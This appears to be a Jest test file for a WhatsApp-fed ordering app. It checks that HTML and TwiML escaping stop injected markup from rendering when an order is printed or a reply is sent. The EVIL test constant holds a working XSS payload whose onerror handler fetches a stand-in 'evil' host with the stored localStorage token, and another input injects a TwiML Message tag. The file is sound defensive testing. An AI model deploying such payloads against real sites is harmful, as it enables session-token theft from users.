import { printBill, esc } from './App';
const { xmlEsc } = require('../api/whatsapp-webhook');

const EVIL = `<img src=x onerror="fetch('//evil/?'+localStorage.token)"><script>alert(1)</script>`;

test('esc neutralises HTML metacharacters', () => {
  expect(esc(`<a href="x" title='y'>&</a>`)).toBe('&lt;a href=&quot;x&quot; title=&#39;y&#39;&gt;&amp;&lt;/a&gt;');
  expect(esc(null)).toBe('');
});

test('printBill writes WhatsApp order text as text, never as markup', () => {
  let html = '';
  const fakeWin = { document: { write: (s) => { html += s; }, close() {} }, print() {} };
  jest.spyOn(window, 'open').mockReturnValue(fakeWin);
  jest.useFakeTimers();
  const order = {
    id: 'PK-1', customer: EVIL, business: EVIL, delivery_location: EVIL, notes: EVIL,
    delivery_date: '2026-12-18',
    items: [{ name: EVIL, qty: 1, unit: 'kg', display_qty: EVIL }],
  };
  printBill(order, {}, [], false);
  expect(html).toContain('Exotic Greens');
  expect(html).not.toMatch(/<img src=x/i);
  expect(html).not.toMatch(/<script/i);
  expect(html).toContain('&lt;script&gt;alert(1)&lt;/script&gt;');
  jest.useRealTimers();
});

test('webhook TwiML reply cannot be broken out of', () => {
  const out = xmlEsc(`Bob</Message><Message to="+1555">spam`);
  expect(out).not.toContain('</Message>');
  expect(out).toBe('Bob&lt;/Message&gt;&lt;Message to=&quot;+1555&quot;&gt;spam');
});
